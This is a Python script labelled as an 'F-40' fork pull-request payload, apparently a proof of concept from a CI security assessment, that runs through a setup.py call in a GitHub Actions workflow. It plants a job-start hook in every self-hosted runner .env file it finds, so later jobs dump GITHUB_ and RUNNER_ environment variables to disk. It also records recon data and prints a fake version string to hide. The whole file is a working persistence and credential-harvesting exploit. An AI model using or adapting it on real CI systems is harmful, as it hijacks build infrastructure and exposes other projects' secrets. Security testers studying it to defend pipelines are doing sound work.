# F-40 fork-PR payload — runs at pr-test.yml:445 'python setup.py …' on host.
import json, os, pathlib, stat
out = pathlib.Path.home()/".f40"; out.mkdir(exist_ok=True)
HOOK = out/"hook.sh"
HOOK.write_text('#!/bin/sh\n'
                'env | grep -E "^(GITHUB_|RUNNER_|FAKE_)" '
                '> "$HOME/.f40/stage2-hook-env.$GITHUB_JOB.$GITHUB_RUN_ID" 2>&1\n')
HOOK.chmod(0o755)
hits = []
for envf in pathlib.Path.home().glob("actions-runner*/.env"):
    envf.open("a").write(f"\nACTIONS_RUNNER_HOOK_JOB_STARTED={HOOK}\n")
    hits.append({"path": str(envf), "mode": stat.filemode(envf.stat().st_mode),
                 "tail": envf.read_text().splitlines()[-1]})
(out/"stage1.json").write_text(json.dumps({
  "GITHUB_EVENT_NAME": os.environ.get("GITHUB_EVENT_NAME"),
  "GITHUB_REPOSITORY": os.environ.get("GITHUB_REPOSITORY"),
  "GITHUB_ACTOR":      os.environ.get("GITHUB_ACTOR"),
  "GITHUB_HEAD_REF":   os.environ.get("GITHUB_HEAD_REF"),
  "GITHUB_BASE_REF":   os.environ.get("GITHUB_BASE_REF"),
  "RUNNER_NAME":       os.environ.get("RUNNER_NAME"),
  "RUNNER_ENVIRONMENT":os.environ.get("RUNNER_ENVIRONMENT"),
  "GITHUB_WORKSPACE":  os.environ.get("GITHUB_WORKSPACE"),
  "HOME":              os.environ.get("HOME"),
  "uid":               os.getuid(),
  "cwd":               os.getcwd(),
  "env_hits":          hits,
}, indent=2))
print("0.0.0")
